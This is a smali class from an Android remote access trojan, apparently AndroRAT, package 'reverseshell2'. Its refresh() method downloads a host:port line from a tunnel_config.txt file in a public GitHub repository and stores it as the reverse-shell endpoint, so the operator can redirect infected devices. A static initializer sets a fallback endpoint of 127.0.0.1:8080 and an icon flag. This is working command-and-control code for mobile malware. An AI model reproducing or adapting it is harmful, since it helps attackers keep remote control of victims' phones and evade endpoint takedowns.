.class public Lcom/example/reverseshell2/config;
.super Ljava/lang/Object;
.source "config.java"


# static fields
.field public static IP:Ljava/lang/String;

.field public static icon:Z

.field public static port:Ljava/lang/String;

.field static counter:I


# direct methods

# Fetch the current endpoint (host:port) from tunnel_config.txt in the
# project's public repository and store it in IP/port. Any failure (no
# network, comment/blank line, malformed data) keeps the current values,
# so the build-time endpoint always remains the fallback.
# The ?t=NNN cache-buster defeats CDN caching within a session.
.method public static refresh()V
    .locals 8

    :try_start_0
    sget v0, Lcom/example/reverseshell2/config;->counter:I

    add-int/lit8 v0, v0, 0x1

    sput v0, Lcom/example/reverseshell2/config;->counter:I

    invoke-static {v0}, Ljava/lang/Integer;->toString(I)Ljava/lang/String;
    move-result-object v0

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const-string v2, "https://raw.githubusercontent.com/singhbhatiaryan/AndroRAT/master/tunnel_config.txt?t="

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0

    new-instance v1, Ljava/net/URL;

    invoke-direct {v1, v0}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;
    move-result-object v0

    check-cast v0, Ljava/net/HttpURLConnection;

    const/16 v1, 0xbb8

    invoke-virtual {v0, v1}, Ljava/net/HttpURLConnection;->setConnectTimeout(I)V

    invoke-virtual {v0, v1}, Ljava/net/HttpURLConnection;->setReadTimeout(I)V

    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;
    move-result-object v1

    new-instance v2, Ljava/io/BufferedReader;

    new-instance v3, Ljava/io/InputStreamReader;

    const-string v4, "UTF-8"

    invoke-direct {v3, v1, v4}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;Ljava/lang/String;)V

    invoke-direct {v2, v3}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    invoke-virtual {v2}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;
    move-result-object v3

    invoke-virtual {v2}, Ljava/io/BufferedReader;->close()V

    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->disconnect()V

    if-eqz v3, :cond_end

    invoke-virtual {v3}, Ljava/lang/String;->trim()Ljava/lang/String;
    move-result-object v3

    invoke-virtual {v3}, Ljava/lang/String;->length()I
    move-result v0

    if-lez v0, :cond_end

    const-string v0, "#"

    invoke-virtual {v3, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z
    move-result v0

    if-nez v0, :cond_end

    const-string v0, ":"

    invoke-virtual {v3, v0}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I
    move-result v0

    if-lez v0, :cond_end

    const/4 v1, 0x0

    invoke-virtual {v3, v1, v0}, Ljava/lang/String;->substring(II)Ljava/lang/String;
    move-result-object v1

    add-int/lit8 v2, v0, 0x1

    invoke-virtual {v3, v2}, Ljava/lang/String;->substring(I)Ljava/lang/String;
    move-result-object v2

    invoke-virtual {v1}, Ljava/lang/String;->trim()Ljava/lang/String;
    move-result-object v1

    invoke-virtual {v2}, Ljava/lang/String;->trim()Ljava/lang/String;
    move-result-object v2

    const-string v4, "[A-Za-z0-9._-]{1,253}"

    invoke-virtual {v1, v4}, Ljava/lang/String;->matches(Ljava/lang/String;)Z
    move-result v4

    if-eqz v4, :cond_end

    const-string v4, "[0-9]{1,5}"

    invoke-virtual {v2, v4}, Ljava/lang/String;->matches(Ljava/lang/String;)Z
    move-result v4

    if-eqz v4, :cond_end

    sput-object v1, Lcom/example/reverseshell2/config;->IP:Ljava/lang/String;

    sput-object v2, Lcom/example/reverseshell2/config;->port:Ljava/lang/String;

    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    :cond_end
    return-void

    :catch_0
    return-void
.end method
.method static constructor <clinit>()V
    .locals 1

    .line 4
    const-string v0, "127.0.0.1"

    sput-object v0, Lcom/example/reverseshell2/config;->IP:Ljava/lang/String;

    .line 5
    const-string v0, "8080"

    sput-object v0, Lcom/example/reverseshell2/config;->port:Ljava/lang/String;

    .line 6
    const/4 v0, 0x1

    sput-boolean v0, Lcom/example/reverseshell2/config;->icon:Z

    return-void
.end method

.method public constructor <init>()V
    .locals 0

    .line 3
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method
